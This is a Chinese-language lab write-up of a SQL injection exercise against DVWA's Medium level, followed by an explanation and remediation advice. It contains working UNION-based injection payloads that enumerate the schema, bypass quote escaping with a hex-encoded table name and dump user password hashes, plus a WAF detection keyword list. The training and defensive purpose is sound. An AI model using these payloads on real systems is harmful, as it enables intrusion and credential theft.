# DVWA SQL 注入 Medium

# 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli/

# 请求
GET /dvwa/vulnerabilities/sqli/?id=1&Submit=Submit HTTP/1.1

# Payload
```
1'                                      # 报错：多了一个引号
1' and 1=1#                             # 依旧报错：引号被转义，且 id 原本不需要引号
1 and 1=1                               # 正常：确认是数值型注入
1' union select 1,2#    #两列都正常回显
1 union select 1,schema_name from information_schema.schemata
1 union select 1,table_name from information_schema.tables where table_schema="dvwa"    # 双引号被转义，报错
1 union select 1,table_name from information_schema.tables where table_schema=database()    # 用 database() 避开引号
1 union select 1,column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273    # .columns；表名用 16 进制绕过引号
1 union select user,password from users
```

# 关键响应
```
column_name
user_id
first_name
last_name
user
password
avatar
```

# 结论

当前输入的参数直接拼进 SQL 语句，没有参数化。Medium 只用 `mysql_real_escape_string` 转义了引号，但这条 SQL 是数值型上下文：`WHERE user_id = $id`，id 外面没有引号，所以 `1 and 1=1`、`1 union select ...` 都不需要引号，转义引号挡不住。本质仍是字符串拼接，缺少整数类型校验/参数化。

影响：可读取 `users` 表的账号和密码哈希；如果数据库账号权限大，还可能读取或修改更多数据。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用预处理语句。这个旧代码用的是 `mysql_*` 扩展，已废弃且不支持预处理，实际修复要换成 `mysqli` 或 PDO。
   ```php
   $id = (int)$_GET['id'];
   $stmt = $db->prepare("SELECT first_name, last_name FROM users WHERE user_id = ?");
   $stmt->bind_param("i", $id);
   $stmt->execute();
   ```
   更小的临时补丁是 `$id = (int)$_GET['id'];`，把 id 强制转成整数；能挡住这条注入，但通用修复还是参数化。
2. **输入校验**：id 只允许整数，非整数直接返回 400，不进入查询。
3. **最小权限**：网站连数据库的账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
4. **错误处理**：不要把 SQL 报错显示给用户，详细错误只写服务器日志，避免泄露表名、字段名。
5. **WAF/日志**：拦截 `union select`、`information_schema`、`%27` 等特征并告警，作为额外一层，不能替代代码修复。

**验证**：修复后 `id=1` 正常返回；原来的 `1 union select ...` 只被当成普通字符串，不再返回 `users` 数据；日志里不再出现 SQL 报错。



